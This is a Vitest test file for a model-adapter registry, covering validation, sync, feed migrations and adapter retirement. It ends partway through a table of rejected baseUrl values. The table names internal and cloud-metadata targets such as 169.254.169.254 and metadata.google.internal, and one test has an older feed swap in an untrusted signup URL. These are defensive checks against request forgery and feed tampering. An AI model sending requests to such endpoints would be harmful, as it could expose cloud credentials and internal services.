import { afterEach, expect, it, vi } from 'vitest';
import { mkdir, mkdtemp, readFile, rm, stat, writeFile } from 'node:fs/promises';
import { readFileSync } from 'node:fs';
import { freezePages } from '../scripts/registry-pages.mjs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { DECLARATIVE_APP_INSTALL, DECLARATIVE_OPENAI_INSTALL, adapterErrors, bundledRegistry, candidateErrors, catalogPolicyErrors, disabledAdapters, isDeclarativeAdapter, isDeclarativeAppAdapter, isSupportedAdapter, knownAdapters, nativeMcpToolProxy, previousCanonicalRegistry, publishedRegistry, publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry, publishedV5Registry, publishedCatalogRegistry, requiresV8App, resolveRegistryMigrations, validateLegacyRegistry, validateRegistry, withCompetencyModelRecords } from './registry.js';
import type { Adapter, Registry } from './registry.js';
import { recommendedAdapters, scoutRetired } from './local/routing.js';
import { catalogModelOrder } from './local/model-catalog.js';
import { dispatchGate } from './model-gate.js';
import { RegistrySync, REGISTRY_INTERVAL } from './local/registry.js';
import { legacyKiloRegistry } from './local/fixtures/kilo-registry.js';

const legacyPublication = JSON.parse(readFileSync(new URL('../site/v4/registry.json', import.meta.url), 'utf8')) as Registry;

const directories: string[] = [];
async function directory() { const path = await mkdtemp(join(tmpdir(), 'grunt-registry-')); directories.push(path); return path; }
afterEach(async () => { vi.restoreAllMocks(); await Promise.all(directories.splice(0).map(path => rm(path, { recursive: true, force: true }))); });

it('preserves the established vetted sources while allowing reviewed pool additions', () => {
  const established = ['opencode', 'zro', 'tokenharbor', 'runcrate', 'mistral-vibe', 'livekit', 'beatapi', 'perch'];
  const ids = bundledRegistry.adapters.map(adapter => adapter.id);
  expect(ids.filter(id => established.includes(id))).toEqual(established);
  for (const adapter of bundledRegistry.adapters) {
    expect(isSupportedAdapter(adapter)).toBe(true);
    expect(disabledAdapters.has(adapter.id)).toBe(false);
  }
  expect(validateRegistry(bundledRegistry)).toEqual(bundledRegistry);
  for (const id of ['cloudflare', 'exaone', 'orcarouter']) {
    expect(ids).toContain(id);
    expect(bundledRegistry.retired).not.toContain(id);
  }
  expect(bundledRegistry.adapters.filter(a => a.tier === 'stable').map(a => [a.id, a.weight])).toEqual([
    ['opencode', 0.13714285714285715], ['zro', 0.18285714285714286], ['tokenharbor', 0.2742857142857143], ['runcrate', 0.2057142857142857]
  ]);
  const experimental = bundledRegistry.adapters.filter(a => a.tier === 'experimental');
  expect(experimental.length).toBeGreaterThanOrEqual(established.length - 5);
  const publishedExperimental = publishedRegistry(bundledRegistry).adapters.filter(adapter => adapter.tier === 'experimental');
  for (const adapter of publishedExperimental) expect(adapter.weight).toBeCloseTo(0.2 / 22, 12);
  expect(bundledRegistry.adapters.filter(a => a.tier === 'stable').reduce((sum, a) => sum + a.weight, 0)).toBeCloseTo(0.8);
  for (const adapter of experimental) expect(adapter.weight).toBeCloseTo(0.2 / 22, 12);
  expect(() => validateRegistry({ ...bundledRegistry, adapters: bundledRegistry.adapters.map(a => a.id === 'tokenharbor' ? { ...a, weight: 0.3 } : a) })).toThrow();
});
it.each([
  { version: 2 }, { published: 'invalid' }, { adapters: [], retired: [] },
  { adapters: [{ ...bundledRegistry.adapters[0], weight: -1 }] },
  { adapters: [{ ...bundledRegistry.adapters[0], modalities: ['video'] }] },
  { adapters: [bundledRegistry.adapters[0], bundledRegistry.adapters[0]] }
])('rejects invalid registries: %j', invalid => { expect(() => validateRegistry({ ...bundledRegistry, ...invalid })).toThrow(); });

it.each(['opencode', 'kilo'])('validates %s model pools without ambiguous scalar settings', id => {
  const registry = structuredClone(id === 'kilo' ? legacyKiloRegistry : bundledRegistry);
  const adapter = registry.adapters.find(a => a.id === id)!;
  delete adapter.model;
  delete adapter.modelFamilies;
  adapter.models = id === 'kilo' ? ['kilo-mock:free'] : ['deepseek-v4.1-flash-free'];
  expect(validateRegistry(registry).adapters.find(a => a.id === id)?.models).toEqual(adapter.models);
  for (const invalid of [[], [''], ['duplicate', 'duplicate'], [123], ['valid', null], ['deepseek/deepseek-v4-pro-0813'], ['nvidia/nemotron-3.5-super-vl:free']]) {
    expect(adapterErrors({ ...adapter, models: invalid })).toContainEqual(expect.objectContaining({ field: 'models' }));
  }
  expect(adapterErrors({ ...adapter, model: 'nvidia/nemotron-3.5-super-vl:free' })).toContainEqual(expect.objectContaining({ field: 'model' }));
  // An unscored model is valid; it routes on the trial share. Context is checked
  // at dispatch against the provider's own value, so a small registry context is not a schema error.
  expect(adapterErrors({ ...adapter, models: ['minimax/minimax-m2.5'] })).toEqual([]);
  expect(adapterErrors({ ...adapter, models: ['unlisted:free'] })).toEqual([]);
});

it('keeps Kilo model pools out of older cache projections', () => {
  const registry = structuredClone(legacyKiloRegistry);
  const kilo = registry.adapters.find(adapter => adapter.id === 'kilo')!;
  delete kilo.model;
  kilo.models = ['kilo-mock:free'];
  expect(validateRegistry(registry).adapters.find(a => a.id === 'kilo')?.models).toEqual(kilo.models);
  const v5 = publishedV5Registry(legacyKiloRegistry, { adapters: [] });
  expect(v5.adapters.find(a => a.id === 'kilo')).not.toHaveProperty('models');
  for (const publish of [previousCanonicalRegistry, publishedV4Registry, publishedV3Registry, publishedV2Registry, publishedV1Registry]) {
    const legacy = publish(registry);
    expect(legacy.adapters.find(a => a.id === 'kilo')).toBeDefined();
    expect(legacy.adapters.find(a => a.id === 'kilo')).not.toHaveProperty('models');
  }
});

it('supports explicit Antseed setup while withholding automatic enrollment until context qualifies', () => {
  expect(knownAdapters.has('antseed-vikey')).toBe(true);
  expect(bundledRegistry.adapters.some(adapter => adapter.id === 'antseed-vikey')).toBe(false);
});

it('gateway down keeps cached list and persists private cache', async () => {
  const path = await directory();
  const updated = { ...bundledRegistry, published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(), adapters: [bundledRegistry.adapters[1]] };
  const fetcher = vi.fn<typeof fetch>().mockResolvedValueOnce(Response.json(updated, { headers: { ETag: '"published"' } })).mockRejectedValue(new Error('offline'));
  const sync = new RegistrySync({ directory: path, fetcher });
  await sync.load(); await sync.sync();
  expect(sync.current).toEqual(updated);
  expect((await stat(join(path, 'registry.json'))).mode & 0o777).toBe(0o600);
  await sync.sync(); expect(sync.current).toEqual(updated);
  const restarted = new RegistrySync({ directory: path, fetcher });
  await restarted.load(); await restarted.sync(); expect(restarted.current).toEqual(updated);
  expect(fetcher.mock.calls[1]![1]?.headers).toMatchObject({ 'If-None-Match': '"published"' });
});
it('syncs at startup and every six hours from UTC midnight, and stops syncing on close', async () => {
  vi.useFakeTimers(); vi.setSystemTime(new Date('2026-11-15T22:00:00Z'));
  const fetcher = vi.fn<typeof fetch>(async () => new Response(null, { status: 304 }));
  const sync = new RegistrySync({ directory: await directory(), fetcher });
  try {
    await sync.start(); expect(fetcher).toHaveBeenCalledOnce();
    await vi.advanceTimersByTimeAsync(2 * 60 * 60 * 1000 - 1); expect(fetcher).toHaveBeenCalledOnce();
    await vi.advanceTimersByTimeAsync(1); expect(fetcher).toHaveBeenCalledTimes(2);
    await vi.advanceTimersByTimeAsync(REGISTRY_INTERVAL); expect(fetcher).toHaveBeenCalledTimes(3);
    await sync.close(); await vi.advanceTimersByTimeAsync(REGISTRY_INTERVAL); expect(fetcher).toHaveBeenCalledTimes(3);
  } finally { await sync.close(); vi.useRealTimers(); }
});
it('keeps the route loop scheduled when a route pass fails to start', async () => {
  vi.useFakeTimers(); vi.setSystemTime(new Date('2026-11-15T23:00:00Z'));
  const notify = vi.fn(), synced = vi.fn().mockReturnValueOnce(undefined).mockImplementationOnce(() => { throw new Error('pass failed'); }).mockReturnValue(undefined);
  const fetcher = vi.fn<typeof fetch>(async () => new Response(null, { status: 304 }));
  const sync = new RegistrySync({ directory: await directory(), fetcher, synced, notify });
  try {
    await sync.start();
    await vi.advanceTimersByTimeAsync(3600000); expect(fetcher).toHaveBeenCalledTimes(2);
    expect(notify).toHaveBeenCalledWith('Background setup incomplete; run usegrunt setup to resume');
    await vi.advanceTimersByTimeAsync(REGISTRY_INTERVAL); expect(fetcher).toHaveBeenCalledTimes(3);
  } finally { await sync.close(); vi.useRealTimers(); }
});

it.each([new Response('bad json'), Response.json({ version: 9 }), new Response(null, { status: 503 }), new Response(null, { status: 304 })])('retains the bundled list on invalid or unavailable responses', async response => {
  const sync = new RegistrySync({ directory: await directory(), fetcher: async () => response });
  await sync.load(); await sync.sync(); expect(sync.current).toEqual(bundledRegistry);
});
it('ignores unknown adapter code and starts a route pass after every sync, changed or not', async () => {
  const synced = vi.fn();
  const unknown = { ...bundledRegistry.adapters[1]!, id: 'unknown', install: 'npm:unknown' };
  const fetcher = vi.fn<typeof fetch>().mockResolvedValueOnce(Response.json({ ...bundledRegistry, published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(), adapters: [bundledRegistry.adapters[0], unknown] }, { headers: { ETag: '"first"' } }))
    .mockResolvedValueOnce(new Response(null, { status: 304 }))
    .mockResolvedValueOnce(Response.json({ ...bundledRegistry, published: new Date(Date.parse(bundledRegistry.published) + 2000).toISOString(), adapters: [bundledRegistry.adapters[1]] }));
  const sync = new RegistrySync({ directory: await directory(), fetcher, synced });
  await sync.load(); await sync.sync(); await sync.sync();
  expect(synced).toHaveBeenCalledTimes(2);
  expect(sync.enabled.map(adapter => adapter.id)).toEqual(['opencode']);
  await sync.sync(); expect(sync.enabled.map(adapter => adapter.id)).toEqual(['zro']);
});
it('preserves released model pools, labels and retirements when projecting an eligible registry', () => {
  const [publishedV1, publishedV2, publishedV3, publishedV4] = [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]
    .map(project => project(legacyPublication)) as [Registry, Registry, Registry, Registry];
  expect(publishedV1.adapters.some(adapter => adapter.install === DECLARATIVE_APP_INSTALL)).toBe(false);
  expect(validateRegistry(publishedV1)).toEqual(publishedV1);
  const greatIds = ['zro', 'tokenharbor', 'runcrate', 'livekit', 'beatapi', 'openference', 'darus', 'millionseek', 'freepi'];
  for (const feed of [publishedV1, publishedV2, publishedV3, publishedV4]) {
    expect(feed.adapters.some(adapter => adapter.id === 'opper')).toBe(false);
    expect(feed.retired).toEqual(expect.arrayContaining(['fikra', 'pollinations', 'reflection-beam']));
    for (const id of greatIds) {
      expect(feed.adapters.find(adapter => adapter.id === id)?.fit, id).toBe('great');
    }
    for (const id of ['opencode', 'perch', 'numes', 'mistral-vibe']) {
      expect(feed.adapters.find(adapter => adapter.id === id)?.fit, id).toBe('possible');
    }
    const opencode = feed.adapters.find(adapter => adapter.id === 'opencode');
    expect(opencode?.models).toEqual(['deepseek-v4.1-flash-free', 'big-pickle']);
    expect(Date.parse(feed.published)).toBeGreaterThan(Date.parse('2026-12-01T15:47:00.000Z'));
  }
});

it.each([true, false, 'legacy'])('reads registries with a legacy toolQualified value of %s', toolQualified => {
  const adapters = bundledRegistry.adapters.map(adapter => adapter.id === 'opencode'
    ? { ...adapter, toolQualified }
    : adapter);
  const current = validateRegistry({ ...bundledRegistry, adapters });
  expect(current.adapters.find(adapter => adapter.id === 'opencode')).toEqual(bundledRegistry.adapters.find(adapter => adapter.id === 'opencode'));
  for (const publish of [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    const feed = validateRegistry(publish(current));
    const opencode = feed.adapters.find(adapter => adapter.id === 'opencode');
    expect(opencode).toMatchObject({ fit: 'possible' });
    expect(opencode).not.toHaveProperty('toolQualified');
  }
});

it('runs migrated providers with the same model and tier from canonical and legacy feeds', () => {
  const ids = ['openference', 'darus', 'millionseek', 'zro', 'runcrate', 'tokenharbor'];
  const previousFeed = legacyPublication;
  expect(previousFeed.declarativeMigrations).toBeUndefined();
  expect(previousFeed.openAiMigrations).toBeUndefined();
  expect(previousFeed.nativeBrowserAuth).toBeUndefined();
  for (const feed of [bundledRegistry, previousFeed]) {
    const runtime = resolveRegistryMigrations(validateRegistry(feed));
    for (const id of ids) {
      const expected = resolveRegistryMigrations(bundledRegistry).adapters.find(adapter => adapter.id === id)!;
      const descriptor = feed.adapters.find(adapter => adapter.id === id)!;
      expect(descriptor.install).toBe(`builtin:${id}`);
      expect(runtime.adapters.find(adapter => adapter.id === id)).toMatchObject({
        install: DECLARATIVE_OPENAI_INSTALL,
        ...(expected.modelFamilies ? { modelFamilies: expected.modelFamilies } : { model: expected.model }),
        weight: descriptor.weight, tier: descriptor.tier,
        modalities: descriptor.modalities,
        declarative: expected.declarative
      });
    }
  }
  const retired = publishedRegistry(bundledRegistry, Date.parse('2027-01-01'));
  expect(retired.retired).toContain('openference');
  expect(resolveRegistryMigrations(retired).adapters.some(adapter => adapter.id === 'openference')).toBe(false);
});

it('publishes model APIs directly while preserving family selections and access contracts', () => {
  const previous = publishedRegistry(bundledRegistry);
  const current = publishedCatalogRegistry(previous);
  for (const id of ['zro', 'tokenharbor', 'runcrate']) {
    const legacy = previous.adapters.find(adapter => adapter.id === id)!;
    const modelApi = current.adapters.find(adapter => adapter.id === id)!;
    expect(legacy.install).toBe(`builtin:${id}`);
    expect(modelApi).toMatchObject({
      install: DECLARATIVE_OPENAI_INSTALL,
      ...(legacy.modelFamilies ? { modelFamilies: legacy.modelFamilies } : { model: legacy.model }),
      weight: legacy.weight, tier: legacy.tier, modalities: legacy.modalities,
      declarative: { compatibleApi: { servedModelAliases: expect.any(Array) }, quotaPolicy: expect.any(Object) }
    });
    expect(modelApi.declarative?.compatibleApi).not.toHaveProperty('modelAttestation');
    expect(previousCanonicalRegistry(current).adapters.find(adapter => adapter.id === id)).toEqual(legacy);
  }
  for (const config of [
    { quotaPolicy: { refill: 'daily', detail: 'Invalid URL', documentation: 'http://example.com/docs' } },
    { compatibleApi: { noConsent: true } },
    { baseUrl: 'https://redirect.example.com' }
  ]) {
    const modified = { ...current, adapters: current.adapters.map(adapter => adapter.id === 'runcrate'
      ? { ...adapter, declarative: { ...adapter.declarative, ...config } } : adapter) };
    expect(() => validateRegistry(modified)).toThrow();
  }
  const substituted = { ...current, adapters: current.adapters.map(adapter => adapter.id === 'runcrate'
    ? { ...adapter, model: 'paid-substitute' } : adapter) };
  expect(() => validateRegistry(substituted)).toThrow();
});

it('upgrades the frozen Darus pin to the current catalog selector', () => {
  const legacy = validateRegistry(legacyPublication);
  expect(legacy.adapters.find(adapter => adapter.id === 'darus')).toMatchObject({
    install: 'builtin:darus', model: 'darus/deepseek-v4.1-flash-1017-FREE'
  });
  for (const registry of [bundledRegistry, legacy]) {
    const migrated = resolveRegistryMigrations(registry).adapters.find(adapter => adapter.id === 'darus')!;
    expect(migrated).not.toHaveProperty('model');
    expect(migrated).toMatchObject({
      modelFamilies: 'scored', signup: 'https://gtw.ai.id/masuk',
      declarative: { baseUrl: 'https://gtw.ai.id', catalog: { equals: { free: true, owned_by: 'GatewayAI' } } }
    });
    expect(migrated.declarative?.catalog?.equals).not.toHaveProperty('id');
  }
});

it('retires disabled routes in the canonical registry before publication applies expiry rules', () => {
  for (const id of ['goedel', 'fikra', 'pollinations', 'reflection-beam', 'aperture-ai', 'inferall', 'anyapi', 'opper']) {
    expect(bundledRegistry.retired ?? [], id).toContain(id);
    expect(bundledRegistry.adapters.map(adapter => adapter.id), id).not.toContain(id);
  }
  // Older compatibility feeds carrying builtin:reflection-beam and builtin:fikra still migrate cleanly
  // while honoring explicit retirement when retired lists those IDs.
  const olderAdapters = [
    ...bundledRegistry.adapters.map(a => ({ ...a })),
    { id: 'reflection-beam', kind: 'model' as const, tier: 'experimental' as const, weight: 0.01, modalities: ['text' as const], install: 'builtin:reflection-beam', model: 'reflection/beam-free', fit: 'poor' as const },
    // Attempt to override Fikra's trusted signup URL and extend its expired offer via an older feed.
    { id: 'fikra', kind: 'model' as const, tier: 'experimental' as const, weight: 0.01, modalities: ['text' as const], install: 'builtin:fikra', signup: 'https://untrusted.example/signup', model: 'deepseek-v4-1-flash-economy-free', status: 'active' as const, expires: '2099-12-31' }
  ];
  const exp = olderAdapters.filter(a => a.tier === 'experimental');
  for (const a of exp) a.weight = 0.2 / exp.length;
  const olderFeed = validateRegistry({
    ...bundledRegistry,
    adapters: olderAdapters,
    modelFamilies: [...bundledRegistry.modelFamilies!, { family: 'Legacy Beam', aliases: ['reflection/beam-free'] }],
    retired: (bundledRegistry.retired ?? []).filter(id => id !== 'reflection-beam' && id !== 'fikra')
  });
  const resolved = resolveRegistryMigrations(olderFeed);
  expect(resolved.adapters.find(a => a.id === 'reflection-beam')).toMatchObject({
    install: DECLARATIVE_OPENAI_INSTALL,
    model: 'reflection/beam-free',
    signup: bundledRegistry.openAiMigrations!['reflection-beam']!.policyUrl,
    declarative: bundledRegistry.openAiMigrations!['reflection-beam']
  });
  const resolvedFikra = resolved.adapters.find(a => a.id === 'fikra');
  expect(resolvedFikra).toMatchObject({
    install: DECLARATIVE_OPENAI_INSTALL,
    model: 'deepseek-v4-1-flash-economy-free',
    signup: 'https://fikraapi.co.ke/account/signup',
    expires: '2026-11-24',
    declarative: bundledRegistry.openAiMigrations!.fikra
  });
  // Even when an older feed marks Fikra active with a future expiry, the baked-in expiry keeps it retired after 2026-11-24.
  expect(scoutRetired(resolvedFikra!, Date.parse('2026-12-04T00:00:00Z'))).toBe(true);
  expect(scoutRetired(resolvedFikra!, Date.parse('2026-11-20T00:00:00Z'))).toBe(false);
  const explicitlyRetired = resolveRegistryMigrations({
    ...olderFeed,
    retired: [...(olderFeed.retired ?? []), 'reflection-beam', 'fikra']
  });
  expect(explicitlyRetired.adapters.find(a => a.id === 'reflection-beam')?.install).toBe('builtin:reflection-beam');
  expect(explicitlyRetired.adapters.find(a => a.id === 'fikra')?.install).toBe('builtin:fikra');
});

it('incorporates live Fly registry updates and advances published past legacy daemon caches', async () => {
  const legacyFloor = Date.parse('2026-11-26T13:51:42.626Z');
  expect(Date.parse(bundledRegistry.published)).toBeGreaterThan(legacyFloor);
  expect(validateRegistry(bundledRegistry)).toEqual(bundledRegistry);
  expect((bundledRegistry.candidates ?? []).map(candidate => candidate.id)).toEqual([
    'unorouter', 'ccode', 'inferbase', 'kyrune', 'tokenrouter', 'axforge', 'regolo', 'amd-tokenlab', 'telnyx', 'vectoree', 'omi', 'copilot'
  ]);
  expect(bundledRegistry.candidates?.find(candidate => candidate.id === 'unorouter')?.models).toEqual(['deepseek-v4.1-flash:free']);
  expect(bundledRegistry.adapters.some(adapter => adapter.id === 'unorouter')).toBe(false);
  expect(bundledRegistry.retired).toContain('alysis-code');
  for (const id of ['exaone', 'orcarouter']) {
    expect(bundledRegistry.retired).not.toContain(id);
    expect(bundledRegistry.adapters.some(adapter => adapter.id === id)).toBe(true);
  }
  expect(bundledRegistry.adapters.find(adapter => adapter.id === 'perch')?.hints).toContain("On this walk Privacy showed 'Your plan is protected'");
  expect(bundledRegistry.adapters.find(adapter => adapter.id === 'nous')?.hints).toContain('The free tier does not give a usable API key.');
  expect(bundledRegistry.adapters.find(adapter => adapter.id === 'nous')?.hints).toContain('The shipped model id qwen/qwen4-max:free is paid.');

  const path = await directory();
  const legacyCached = { ...bundledRegistry, published: '2026-11-26T13:51:42.626Z', adapters: [bundledRegistry.adapters[0]!] };
  await writeFile(join(path, 'registry.json'), JSON.stringify({ registry: legacyCached, etag: '"legacy-fly"' }), { mode: 0o600 });
  const sync = new RegistrySync({ directory: path, fetcher: async () => Response.json(bundledRegistry, { headers: { ETag: '"canonical"' } }) });
  await sync.load();
  expect(sync.current.published).toBe(bundledRegistry.published);
  await sync.sync();
  expect(sync.current).toEqual(publishedRegistry(bundledRegistry));
});
it('preserves signup hints for a candidate awaiting promotion', () => {
  const axforge = (bundledRegistry.candidates ?? []).find(candidate => candidate.id === 'axforge');
  expect(axforge?.hints).toContain('id.atom9.com');
  expect(axforge?.hints).toContain('Unlock your free tokens, or pay');
  expect(axforge?.blockedGate).toMatchObject({ reason: 'card', checkedAt: '2026-12-02' });
  const telnyx = (bundledRegistry.candidates ?? []).find(candidate => candidate.id === 'telnyx');
  const vectoree = (bundledRegistry.candidates ?? []).find(candidate => candidate.id === 'vectoree');
  expect(telnyx?.blockedGate).toBeUndefined();
  expect(telnyx?.notes).toContain('10038');
  expect(vectoree?.blockedGate).toBeUndefined();
  expect(vectoree?.notes).toContain('Verified Dec 6');
  expect(vectoree?.notes).toContain('1048576');
  expect(vectoree?.notes).toContain('1310720');
  expect(vectoree?.notes).toContain('Turnstile');
  expect(vectoree?.notes).toContain('HTTP 429');
  expect(vectoree?.notes).toContain('PAYG wallet-only');
  expect(bundledRegistry.adapters.some(adapter => adapter.id === 'telnyx' || adapter.id === 'vectoree')).toBe(false);
});
it('never sends an explicit registry override to another host', async () => {
  const fetcher = vi.fn<typeof fetch>().mockRejectedValue(new Error('offline'));
  const sync = new RegistrySync({ directory: await directory(), url: 'https://custom.test/v1/registry', fetcher });
  await sync.sync();
  expect(fetcher).toHaveBeenCalledOnce();
  expect(fetcher.mock.calls[0]![0]).toBe('https://custom.test/v1/registry');
});

it('ranks active routes by weight and excludes retired routes', () => {
  const base = bundledRegistry.adapters.find(adapter => adapter.id === 'zro')!;
  const ranked = recommendedAdapters(bundledRegistry, Date.parse('2026-12-01T19:00:00Z'));
  expect(ranked.slice(0, 4).map(adapter => adapter.id)).toEqual(['tokenharbor', 'runcrate', 'zro', 'opencode']);
  expect(ranked.map(adapter => adapter.id)).not.toContain('kilo');
  expect(ranked.map(adapter => adapter.id)).not.toContain('reflection-beam');
  expect(scoutRetired({ ...base, expires: '2026-11-19' }, Date.parse('2026-11-19T23:59:59Z'))).toBe(false);
  expect(scoutRetired({ ...base, expires: '2026-11-19' }, Date.parse('2026-11-20T00:00:00Z'))).toBe(true);
  for (const bad of [{ status: 'soon' }, { expires: '19 Nov' }, { expires: 20261119 }]) {
    expect(() => validateRegistry({ ...bundledRegistry, adapters: [{ ...base, ...bad }] })).toThrow('Invalid adapter registry');
  }
});

it.each([{ status: ['inactive'] }, { status: 1 }])('rejects non-string scout enums: %j', fields => {
  const registry = structuredClone(bundledRegistry);
  Object.assign(registry.adapters[0]!, fields);
  expect(() => validateRegistry(registry)).toThrow('Invalid adapter registry');
});


const validCandidate = { id: 'newco', signup: 'https://newco.example/signup', hints: 'Press Sign up.' };
it.each([
  {}, null, undefined, 'invalid', 1, [null],
  [{ ...validCandidate, id: 'Invalid ID' }],
  [{ ...validCandidate, signup: 'http://newco.example/' }],
  [{ ...validCandidate, hints: '' }],
  [{ ...validCandidate, hints: undefined }],
  [{ ...validCandidate, name: 7 }],
  [{ ...validCandidate, models: ['duplicate', 'duplicate'] }],
  [{ ...validCandidate, docs: 'not a URL' }],
  [{ ...validCandidate, notes: 'x'.repeat(501) }],
  [{ ...validCandidate, unexpected: true }],
  [validCandidate, validCandidate],
  [{ ...validCandidate, id: 'kilo' }],
  Array.from({ length: 101 }, (_, i) => ({ ...validCandidate, id: `candidate-${i}` }))
].map(candidates => ({ candidates })))('rejects a registry with invalid candidates: %#', ({ candidates }) => {
  expect(() => validateRegistry({ ...bundledRegistry, candidates })).toThrow('Invalid adapter registry');
});

it('accepts absent, empty and 100 valid candidates without changing their fields', () => {
  const { candidates: _candidates, ...withoutCandidates } = bundledRegistry;
  expect(validateRegistry(withoutCandidates)).toEqual(withoutCandidates);
  expect(validateRegistry({ ...withoutCandidates, candidates: [] }).candidates).toEqual([]);
  const candidates = Array.from({ length: 100 }, (_, i) => ({ ...validCandidate, id: `candidate-${i}`,
    name: 'New provider', models: ['free-model'], docs: 'https://newco.example/docs', notes: 'Free tier.' }));
  expect(validateRegistry({ ...withoutCandidates, candidates }).candidates).toEqual(candidates);
});

it('keeps no active bundled promotional adapter past its configured expiry', () => {
  expect(bundledRegistry.adapters.some(adapter => adapter.id === 'fikra')).toBe(false);
  expect(bundledRegistry.retired).toContain('fikra');
  expect(publishedRegistry(bundledRegistry).retired).toContain('fikra');
});

it('reads shipped adapter modalities from the registry', () => {
  const textOnly = bundledRegistry.adapters.find(adapter => adapter.id === 'zro')!;
  const image = ['tokenharbor', 'runcrate', 'cloudflare'];
  for (const id of image) {
    const adapter = bundledRegistry.adapters.find(entry => entry.id === id)!;
    expect(adapter.modalities).toEqual(['text', 'image']);
    expect(adapterErrors(adapter)).toEqual([]);
  }
  expect(textOnly.modalities).toEqual(['text']);
  expect(adapterErrors({ ...textOnly, modalities: ['text', 'image'] })).toEqual([]);
  expect(adapterErrors({ ...textOnly, modalities: ['image'] })).toEqual([expect.objectContaining({ field: 'modalities' })]);
  for (const adapter of bundledRegistry.adapters) {
    if (!image.includes(adapter.id)) expect(adapter.modalities).toEqual(['text']);
  }
});

it('publishes the remaining image routes as text-only in the v1 and v2 feeds that usegrunt <= 0.10.25 validates', () => {
  const imageIds = (registry: { adapters: Adapter[] }) => registry.adapters.filter(adapter => adapter.modalities.includes('image')).map(adapter => adapter.id);
  expect(imageIds(publishedRegistry(bundledRegistry)).sort()).toEqual(['cloudflare', 'runcrate', 'tokenharbor']);
  for (const legacy of [publishedV2Registry(bundledRegistry), publishedV1Registry(bundledRegistry)]) {
    expect(imageIds(legacy)).toEqual([]);
    const unknownBuiltins = ['cloudflare', 'gemini'];
    expect(legacy.adapters.some(adapter => unknownBuiltins.includes(adapter.id))).toBe(false);
    expect(legacy.adapters.map(adapter => adapter.id)).toEqual(expect.arrayContaining(['tokenharbor', 'runcrate']));
    expect(validateRegistry(legacy)).toEqual(legacy);
  }
});

it('keeps retired model offers out of the published pool', () => {
  const removed = ['gemini', 'zai', 'kenari', 'aperture-ai', 'inferall', 'anyapi', 'opper', 'kilo'];
  const legacyFeeds = [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]
    .map(publish => publish(bundledRegistry));
  for (const feed of [bundledRegistry, publishedRegistry(bundledRegistry), publishedCatalogRegistry(bundledRegistry), ...legacyFeeds]) {
    expect(feed.retired).toEqual(expect.arrayContaining(removed));
    expect(feed.adapters.filter(adapter => removed.includes(adapter.id))).toEqual([]);
  }
});

const validDeclarative: Adapter = {
  id: 'promo-free',
  kind: 'model',
  tier: 'experimental',
  weight: 0.01,
  modalities: ['text'],
  install: DECLARATIVE_OPENAI_INSTALL,
  model: 'deepseek-v4.1-flash:free',
  signup: 'https://promo.example/signup',
  hints: "On /signup press 'Continue with Google', then on /keys create key named grunt and press 'Copy'.",
  expires: '2026-12-31',
  declarative: {
    baseUrl: 'https://api.promo.example',
    apiPath: '/v1/chat/completions',
    modelsEndpoint: '/v1/models',
    zeroPriceCheck: 'models_catalog',
    disclosure: 'Prompts pass through Promo API and its upstream host. Retention and training are unverified.',
    policyVersion: '2026-11-25',
    policyUrl: 'https://promo.example/privacy',
    name: 'Promo Free',
    minContextLength: 65536
  }
};

it('accepts valid declarative OpenAI-compatible adapters and exposes them via RegistrySync.enabled', async () => {
  expect(adapterErrors(validDeclarative)).toEqual([]);
  expect(isDeclarativeAdapter(validDeclarative)).toBe(true);
  const noneCheck: Adapter = {
    ...validDeclarative,
    id: 'promo-none',
    declarative: {
      baseUrl: 'https://api.promo-none.example',
      apiPath: '/openai/v1/chat/completions',
      zeroPriceCheck: 'none',
      stream: true,
      disclosure: 'Prompts pass through Promo None.',
      policyVersion: '2026-11-25-v1',
      policyUrl: 'https://promo-none.example/privacy'
    }
  };
  expect(adapterErrors(noneCheck)).toEqual([]);
  const updated = validateRegistry({
    ...bundledRegistry,
    published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(),
    adapters: [{ ...bundledRegistry.adapters[0]!, weight: 0.8 }, { ...validDeclarative, weight: 0.2 }]
  });
  const sync = new RegistrySync({ directory: await directory(), fetcher: async () => Response.json(updated) });
  await sync.load();
  await sync.sync();
  expect(sync.enabled.map(adapter => adapter.id)).toEqual(['opencode', 'promo-free']);
});

it.each([
  ['http baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'http://api.promo.example' } }],
  ['loopback IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://127.0.0.1' } }],
  ['loopback IPv6', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://[::1]' } }],
  ['decimal IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://2130706433' } }],
  ['hex IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://0x7f000001' } }],
  ['link-local metadata IP', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://169.254.169.254' } }],
  ['RFC1918 10/8', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://10.0.0.1' } }],
  ['RFC1918 172.16/12', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://172.16.0.1' } }],
  ['RFC1918 192.168/16', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://192.168.1.1' } }],
  ['public IP literal', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://8.8.8.8' } }],
  ['localhost hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://localhost' } }],
  ['.localhost subdomain', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.localhost' } }],
  ['.local hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://service.local' } }],
  ['.internal hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://metadata.google.internal' } }],
  ['single-label hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://redis' } }],
  ['Squire proxy host', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://trusty-squire-api.fly.dev' } }],
  ['credentials in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://user:pass@api.promo.example' } }],
  ['query in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example?a=1' } }],
  ['fragment in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example#frag' } }],
